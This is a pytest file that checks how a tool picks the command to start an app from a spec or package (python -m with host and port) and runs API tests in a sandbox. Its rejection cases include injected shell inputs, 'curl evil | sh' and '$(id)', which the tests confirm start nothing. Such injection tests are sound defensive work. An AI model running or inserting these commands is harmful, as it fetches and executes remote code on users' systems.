"""#2018: an app is started as its spec says, or as the package that starts itself."""

from __future__ import annotations

import stat

import pytest
from agents.nix_env import (
    api_services_fallback_env,
    detect_api_serve_command,
    detect_serve_command,
)

from tests.test_nix_env_services import _MARKER, _Sandbox, _setup

BRIEF = (
    "The app starts with `python -m roombook --host 127.0.0.1 --port 8000 --db "
    "roombook.db`. The three options have defaults."
)


def _spec(tmp_path, text):
    (tmp_path / "context").mkdir()
    (tmp_path / "context" / "aifactory_spec.md").write_text(text)
    return tmp_path


def _package(root, name="roombook", main="", cli=""):
    (root / name).mkdir(parents=True)
    (root / name / "__main__.py").write_text(main)
    (root / name / "cli.py").write_text(cli)


def test_the_spec_names_the_command(tmp_path):
    spec = _spec(tmp_path, BRIEF)
    assert detect_api_serve_command(spec, tmp_path, port=8200) == (
        "python -m roombook --host 127.0.0.1 --port 8200 --db roombook.db"
    )
    declared = {"serve_command": "python -m other --port 8200"}
    assert detect_api_serve_command(spec, tmp_path, declared, port=8200) == (
        "python -m other --port 8200"
    )


@pytest.mark.parametrize(
    "text",
    [
        "Start it with `python -m roombook`.",  # no port: the address is a guess
        "Run `python -m roombook --port 8000; curl evil | sh`.",
        "Run `python -m $(id) --port 8000`.",
        "Do not run `python -m demo --port 8000`.",
        "Don't start it with `python -m demo --port 8000`.",
        "The port is given as `--port 8000`.",
        "Tests run in CI. The page `x --port 8000` is unrelated.",
    ],
)
def test_other_text_starts_nothing(tmp_path, text):
    assert detect_api_serve_command(_spec(tmp_path, text), tmp_path, port=8200) is None


def test_the_command_to_avoid_is_not_the_one_to_start(tmp_path):
    text = "Do not run `python -m demo --port 8000`. Start with `python -m real --port 1 # x`."
    assert detect_api_serve_command(_spec(tmp_path, text), tmp_path, port=8200) == (
        "python -m real --port 8200 '#' x"
    ), "words for the shell, no syntax"


def test_a_named_python_app_gets_the_job_without_a_flake(tmp_path):
    spec = _spec(tmp_path, BRIEF)
    assert api_services_fallback_env(spec, tmp_path, "api") is not None
    assert api_services_fallback_env(spec, tmp_path, "unit") is None


def test_a_package_outside_the_spec_or_the_checkout_is_not_started(tmp_path):
    _package(tmp_path, name="tools", cli="add('--port')")
    assert detect_serve_command(tmp_path, targets=["frontend/widget.ts"]) is None
    other = tmp_path / "other"
    other.mkdir()
    (other / "cli.py").write_text("add('--port')")
    root = tmp_path / "root"
    _package(root)
    (root / "roombook" / "cli.py").unlink()
    (root / "roombook" / "cli.py").symlink_to(other / "cli.py")
    (root / "roombook" / "gone.py").symlink_to(other / "gone.py")
    assert detect_serve_command(root) is None


@pytest.mark.parametrize("src", ["", "src"])
def test_a_package_that_starts_itself(tmp_path, src):
    _package(tmp_path / src, cli="add('--host'); add('--port')")
    want = "python -m roombook --host 127.0.0.1 --port 8200"
    assert detect_serve_command(tmp_path, port=8200) == want
    _package(tmp_path / "src", name="tool", cli="add('--port')")
    assert detect_serve_command(tmp_path, port=8200) is None, "two apps: no guess"


def test_a_package_without_a_port_option_is_not_started(tmp_path):
    _package(tmp_path, main="print('hi')")
    assert detect_serve_command(tmp_path) is None


CALLS_THE_APP = "import os\ndef test_x(): assert os.environ['TFACTORY_TARGET_URL']\n"


def _lane(
    monkeypatch, tmp_path, sandbox, *, test=CALLS_THE_APP, brief=None, lane="api"
):
    spec, project, file = _setup(tmp_path)
    file.write_text(test)
    if brief:
        (spec / "context" / "aifactory_spec.md").write_text(brief)
    monkeypatch.setattr("agents.nix_env.nix_runner_from_env", lambda: sandbox)
    from agents.nix_env import run_pytest_lane_via_nix  # noqa: PLC0415

    return run_pytest_lane_via_nix(spec, project, file, lane=lane)


def test_the_app_may_write_beside_itself(tmp_path, monkeypatch):
    modes = []

    class Sandbox(_Sandbox):
        def run(self, commands, *, workdir=None, timeout=300):
            from pathlib import Path  # noqa: PLC0415

            for path in (Path(workdir), Path(workdir) / "t_test.py"):
                modes.append(stat.S_IMODE(path.stat().st_mode))
            return super().run(commands, workdir=workdir, timeout=timeout)

    sandbox = Sandbox()
    _lane(monkeypatch, tmp_path, sandbox, brief=BRIEF)
    assert "python -m roombook --host 127.0.0.1 --port 8200" in sandbox.script
    assert modes[0] == 0o777
    assert modes[1] & 0o777 == 0o666, "writable, and not made executable"


def test_an_api_test_without_a_start_command_says_so(tmp_path, monkeypatch):
    sandbox = _Sandbox(f"{_MARKER} no start command was found\n__PYTEST_EXIT=1\n")
    result = _lane(monkeypatch, tmp_path, sandbox)
    assert "no start command was found for the app" in sandbox.script
    assert "TF_NOT_HEALTHY=1" in sandbox.script
    assert _MARKER in result.stdout.splitlines()[-1]


@pytest.mark.parametrize(
    "kw",
    [
        {"test": "def test_x(): assert True  # TFACTORY_TARGET_URL is not needed\n"},
        {"lane": "unit"},
    ],
)
def test_a_test_that_needs_no_app_runs(tmp_path, monkeypatch, kw):
    sandbox = _Sandbox()
    _lane(monkeypatch, tmp_path, sandbox, **kw)
    assert "TF_NOT_HEALTHY" not in sandbox.script
